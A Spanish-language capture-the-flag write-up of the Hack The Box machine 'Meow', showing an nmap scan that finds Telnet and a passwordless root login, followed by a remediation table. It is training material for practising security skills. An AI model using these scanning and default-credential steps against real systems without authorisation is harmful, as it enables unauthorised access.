# Hack The Box — Meow

| | |
|---|---|
| Plataforma | Hack The Box, Starting Point (Tier 0) |
| Sistema | Linux (Ubuntu 20.04) |
| Dificultad | Very Easy |
| Fecha | 04/11/2026 |
| Herramientas | openvpn, nmap, telnet |

## Resumen

La máquina expone **Telnet** (puerto 23) y permite iniciar sesión como **root sin contraseña**. Acceso total inmediato, sin escalada.

## 1. Reconocimiento

```bash
sudo openvpn starting_point.ovpn
```

```bash
nmap -sC -sV -oN meow_nmap.txt <IP_OBJETIVO>
```

```
PORT   STATE SERVICE VERSION
23/tcp open  telnet  Linux telnetd
```

Un único servicio: Telnet, un protocolo antiguo de administración remota que **no cifra nada**.

## 2. Explotación

Ante un Telnet expuesto, lo primero es probar credenciales por defecto o vacías:

```bash
telnet <IP_OBJETIVO>
```

```
Meow login: root
Welcome to Ubuntu 20.04.2 LTS ...
root@Meow:~#
```

## 3. Evidencia

```bash
cat flag.txt
```

Flag obtenida (oculta en este write-up).

## Vulnerabilidades y remediación

| Severidad | Vulnerabilidad | Remediación |
|---|---|---|
| Crítica | Cuenta root sin contraseña | Contraseñas robustas; prohibir el login remoto de root |
| Alta | Telnet sin cifrado expuesto | Sustituir por SSH y cerrar el puerto 23 |

## Lo que aprendí

- El flujo básico: VPN → `nmap -sC -sV` → investigar cada servicio.
- Probar siempre credenciales por defecto antes de buscar algo complicado.
